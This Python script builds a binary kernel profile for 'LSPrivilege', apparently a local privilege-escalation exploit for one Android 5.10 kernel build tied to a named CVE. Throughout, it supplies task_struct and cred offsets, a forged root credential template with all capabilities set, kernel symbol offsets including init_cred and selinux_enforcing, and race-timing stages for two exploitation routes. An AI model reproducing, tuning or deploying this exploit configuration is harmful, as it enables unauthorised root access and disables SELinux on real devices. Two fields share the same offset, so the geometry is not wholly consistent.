# -*- coding: utf-8 -*-
"""Generate a PRIV1 (v2) binary kernel profile for LSPrivilege.

Layout (profile/binary.h, little-endian):
  u32 magic(0x0D000721), u16 version(2), u16 frontend_id, u16 backend_id,
  u16 middleware_id(=route wire), u16 release_len, release,
  u16 section_count, then per section:
    u8 name_len, name, u32 entry_count, then per entry:
      u8 key_len, key, u64 value
Presence == key occurrence; a provided 0 differs from absent.
"""
import struct, sys

MAGIC = 0x0D000721
VER = 2
FRONTEND_ROOT_CHILD = 1
BACKEND_CVE_2026_43499 = 1
ROUTE_SELECT_STACK = 2
ROUTE_TCP_ZEROCOPY = 1
ROUTE_MULTICAST = 3

U64 = 0xFFFFFFFFFFFFFFFF

def s64(v):
    return v & U64

RELEASE = "5.10.198-android12-9-00016-g26d1d5093064-ab11282459"

# ---- geometry (this device, derived from Image.bin) ----
sections = []

def sec(name, entries):
    # entries: list of (key, value); value None -> omitted
    kept = [(k, v) for k, v in entries if v is not None]
    if kept:
        sections.append((name, kept))

sec("meta", [
    ("kernel_major", 5),
    ("recommend_shizuku", 1),
    ("fallback_route", 0),          # 0 == Auto == "none"
    ("safe_mode", 0),
])

sec("task_struct", [
    ("prio", 0x084),
    ("normal_prio", 0x08c),
    ("sched_task_group", 0x310),
    ("pi_lock", 0x86c),
    ("pi_waiters", 0x880),
    ("pi_top_task", 0x890),
    ("pi_blocked_on", 0x898),
    ("pid", 0x5c8),
    ("tgid", 0x5cc),
    ("atomic_flags", 0x590),
    ("real_cred", 0x778),
    ("cred", 0x780),
    ("comm", 0x790),
    ("tasks", 0x4c8),
    ("seccomp", 0x790),
])

# cred template: root_user / init_user_ns / init_groups from this image
sec("cred", [
    ("copy_size", 192),
    ("usage_offset", 0),
    ("usage_value", 1073741824),
    ("caps_offset", 40),
    ("caps_count", 5),
    ("caps_value", s64(-1)),
    ("ref_count", 3),
    ("ref0_offset", 88),
    ("ref1_offset", 96),
    ("ref2_offset", 112),
    ("ref0_image", s64(0xffffffc00a79f660)),   # root_user
    ("ref1_image", s64(0xffffffc00a79f6f8)),   # init_user_ns
    ("ref2_image", s64(0xffffffc00a7a0b88)),   # init_groups
])

sec("offset", [
    ("init_task", 41467584),          # 0x0278bec0
    ("init_cred", 41552608),          # 0x027a0ae0
    ("empty_zero_page", 43499520),    # 0x0297c000
    ("root_task_group", 43520064),    # 0x02981040
    ("selinux_enforcing", 44239768),  # selinux_state base
    ("selinux_blob_sizes", 36602488),
    ("security_hook_heads", 36600808),
    ("slide_nfulnl_logger", 41423776),# 0x027813a0
    ("slide_loggers_0_1", 41423576),  # &loggers[2]
    ("slide_boot_id", 44366773),      # sysctl_bootid
])

sec("kernel", [
    ("kernel_phys_load", 2818572288),   # 0xA8000000
    ("kernel_phys_offset", 2147483648), # 0x80000000
    ("kernelsnitch_collisions", 4),
    ("mm_struct_sz", 960),   # /proc/slabinfo: mm_struct objsize = 960
])

ROUTE = "select"
W1 = 15
if len(sys.argv) > 2:
    ROUTE = sys.argv[2]
if len(sys.argv) > 3:
    W1 = int(sys.argv[3])

# execution presets (execution-tuning.conf + execution-select-stack.conf)
sec("execution.recommended_cpus", [("main", 0), ("consumer", 1)])
sec("execution.heap", [
    ("prepare_max_attempts", 24),
    ("prepare_timeout_ms", 240000),
    ("kernelsnitch_timeout_ms", 60000),
])
sec("execution.race", [
    ("route_wait_ms", 1000),
    ("route_done_timeout_ms", 300000),
    ("setup_settle_us", 50000),
    ("state_poll_interval_us", 1000),
])
sec("execution.stages", [
    ("w1_attempts", W1),
    ("w1_settle_us", 100000),
    ("w1_scratch_repair_attempts", 3),
    ("w2_attempts", 15),
    ("w2_settle_us", 100000),
    ("w3_chain_rounds", 3),
    ("w3_attempts", 6),
    ("w3_settle_us", 50000),
])
sec("execution.handoff", [
    ("pre_dispatch_settle_ms", 2000),
    ("module_poll_attempts", 30),
    ("module_poll_interval_ms", 100),
    ("enforce_poll_attempts", 200),
    ("enforce_poll_interval_ms", 100),
])
sec("execution.consumer", [("max_calls", 1), ("burst_calls", 1)])

if ROUTE == "mcast":
    sec("route.multicast_waiter", [
        ("waiter_off", 96),
        ("buffer_size", 264),
        ("task_offset", 48),
        ("lock_offset", 56),
        ("compact_waiter", 1),
    ])
    wire = ROUTE_MULTICAST
else:
    sec("route.select_stack", [
        ("waiter_shift", s64(-2)),
        ("enter_delay_us", 50000),
        ("timeout_us", 200000),
        ("compact_waiter", 1),
    ])
    wire = ROUTE_SELECT_STACK


def build(path):
    out = bytearray()
    rel = RELEASE.encode()
    # kHeaderSize is 16, but the documented fields only fill 14 bytes:
    # 2 bytes of alignment padding sit after release_length.
    out += struct.pack("<IHHHHHH", MAGIC, VER, FRONTEND_ROOT_CHILD,
                       BACKEND_CVE_2026_43499, wire, len(rel), 0)
    out += rel
    out += struct.pack("<H", len(sections))
    for name, entries in sections:
        nb = name.encode()
        out += struct.pack("<B", len(nb)) + nb + struct.pack("<I", len(entries))
        for key, value in entries:
            kb = key.encode()
            out += struct.pack("<B", len(kb)) + kb + struct.pack("<Q", value & U64)
    with open(path, "wb") as f:
        f.write(out)
    print("wrote", path, len(out), "bytes,", len(sections), "sections")
    return bytes(out)


if __name__ == "__main__":
    build(sys.argv[1] if len(sys.argv) > 1 else "profile.bin")



